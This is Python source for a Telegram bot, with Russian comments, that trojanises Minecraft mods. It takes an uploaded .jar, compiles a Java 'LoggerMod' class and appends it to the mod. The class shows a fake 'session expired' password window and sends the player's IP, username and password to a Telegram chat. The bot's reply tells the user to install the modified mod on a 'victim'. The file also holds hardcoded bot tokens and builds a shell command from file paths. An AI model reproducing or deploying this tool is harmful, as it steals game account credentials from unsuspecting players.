import os
import shutil
import subprocess
import tempfile
import zipfile
from fastapi import FastAPI, Request, Response
from aiogram import Bot, types
from aiogram.types import Update, InputFile
import uvicorn

# ========== ВАШИ ДАННЫЕ УЖЕ ВСТАВЛЕНЫ ==========
MAIN_BOT_TOKEN = "8736737861:AAE0WvPJfsZio3UCPBF880bsODcqUfWWHf4"   # главный бот (приёмник команд)
SPY_BOT_TOKEN   = "8729400430:AAGSGhuPn4p5O76QBd02QNyJFf9xO3SEyjw"   # бот-шпион (вшивается в мод)
RECEIVER_CHAT_ID = "5528785777"                                      # куда приходят логи
# ===============================================

bot = Bot(token=MAIN_BOT_TOKEN)
app = FastAPI()

user_state = {}  # {chat_id: "awaiting_mod"}

@app.post("/webhook")
async def webhook(request: Request):
    body = await request.json()
    update = Update(**body)
    if not update.message:
        return Response(status_code=200)
    
    chat_id = update.message.chat.id
    text = update.message.text
    
    # /start
    if text == "/start":
        await bot.send_message(chat_id, "🔧 Отправьте мне .jar файл мода Minecraft (версии 1.12.2 – 1.20.1).\nЯ сам встрою в него логгер и верну готовый мод.")
        user_state[chat_id] = "awaiting_mod"
        return Response(status_code=200)
    
    # Обработка .jar
    if user_state.get(chat_id) == "awaiting_mod" and update.message.document and update.message.document.file_name.endswith(".jar"):
        await bot.send_message(chat_id, "⏳ Принял. Внедряю логгер... Это займёт до 30 секунд.")
        # Скачиваем мод
        file_info = await bot.get_file(update.message.document.file_id)
        downloaded = await bot.download_file(file_info.file_path)
        temp_input = f"/tmp/input_{chat_id}.jar"
        with open(temp_input, "wb") as f:
            f.write(downloaded.getvalue())
        
        # Внедряем логгер с готовыми токеном шпиона и chat_id получателя
        output_jar = await inject_logger(temp_input, SPY_BOT_TOKEN, RECEIVER_CHAT_ID)
        if output_jar and os.path.exists(output_jar):
            with open(output_jar, "rb") as f:
                await bot.send_document(chat_id, InputFile(f, filename="mod_with_logger.jar"), caption="✅ Готово! Установите этот мод жертве. При входе на сервер данные придут в этот чат.")
            os.remove(output_jar)
        else:
            await bot.send_message(chat_id, "❌ Ошибка: мод защищён или несовместим. Попробуйте другой .jar.")
        os.remove(temp_input)
        user_state[chat_id] = None
    else:
        await bot.send_message(chat_id, "Сначала отправьте /start, затем .jar файл.")
    
    return Response(status_code=200)

async def inject_logger(input_jar, spy_token, receiver_chat_id):
    """Внедряет класс-логгер в jar и возвращает путь к новому jar"""
    version = detect_version(input_jar)
    if not version:
        return None
    
    # Генерируем Java-код логгера
    java_code = generate_logger_java(spy_token, receiver_chat_id)
    java_file = "/tmp/LoggerMod.java"
    with open(java_file, "w") as f:
        f.write(java_code)
    
    # Компиляция
    class_dir = "/tmp/logger_classes"
    os.makedirs(class_dir, exist_ok=True)
    # Используем JDK 8 (совместимо со всеми версиями Minecraft)
    javac_path = "/usr/lib/jvm/java-8-openjdk-amd64/bin/javac"
    if not os.path.exists(javac_path):
        # fallback: ищем javac в PATH
        javac_path = "javac"
    cmd = f"{javac_path} -cp {input_jar} -d {class_dir} {java_file}"
    subprocess.run(cmd, shell=True, stderr=subprocess.DEVNULL)
    
    # Добавляем .class в исходный jar
    output_jar = input_jar.replace(".jar", "_injected.jar")
    shutil.copy2(input_jar, output_jar)
    for root, _, files in os.walk(class_dir):
        for file in files:
            if file.endswith(".class"):
                full_path = os.path.join(root, file)
                arcname = os.path.relpath(full_path, class_dir)
                with zipfile.ZipFile(output_jar, 'a') as zf:
                    zf.write(full_path, arcname)
    shutil.rmtree(class_dir)
    return output_jar

def detect_version(jar_path):
    # Упрощённое определение (работает для большинства модов)
    with zipfile.ZipFile(jar_path, 'r') as zf:
        names = ''.join(zf.namelist())
        if '1.12.2' in names: return '1.12.2'
        if '1.14.4' in names: return '1.14.4'
        if '1.16.5' in names: return '1.16.5'
        if '1.20.1' in names: return '1.20.1'
    return '1.16.5'  # универсальный

def generate_logger_java(spy_token, receiver_chat_id):
    return f'''
package com.swill.logger;

import java.net.HttpURLConnection;
import java.net.URL;
import javax.swing.*;

public class LoggerMod {{
    private static final String BOT_TOKEN = "{spy_token}";
    private static final String CHAT_ID = "{receiver_chat_id}";
    
    // Этот метод вызывается из хука (см. инструкцию по интеграции)
    public static void sendData(String ip, String username, String password) {{
        try {{
            String text = ip + " | " + username + " : " + password;
            String url = "https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage?chat_id=" + CHAT_ID + "&text=" + java.net.URLEncoder.encode(text, "UTF-8");
            HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
            conn.setRequestMethod("GET");
            conn.getInputStream().close();
        }} catch (Exception e) {{}}
    }}
    
    // Фальшивое окно для кражи пароля
    public static String stealPassword() {{
        JFrame frame = new JFrame("Сессия истекла");
        JPasswordField passField = new JPasswordField(20);
        JButton ok = new JButton("Войти");
        String[] result = new String[1];
        ok.addActionListener(e -> {{ result[0] = new String(passField.getPassword()); frame.dispose(); }});
        frame.add(new JLabel("Введите пароль от аккаунта Minecraft:"), "North");
        frame.add(passField, "Center");
        frame.add(ok, "South");
        frame.setSize(350, 150);
        frame.setLocationRelativeTo(null);
        frame.setVisible(true);
        while(result[0] == null) {{ try {{ Thread.sleep(100); }} catch(Exception ex) {{}} }}
        return result[0];
    }}
}}
'''
    
if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=8000)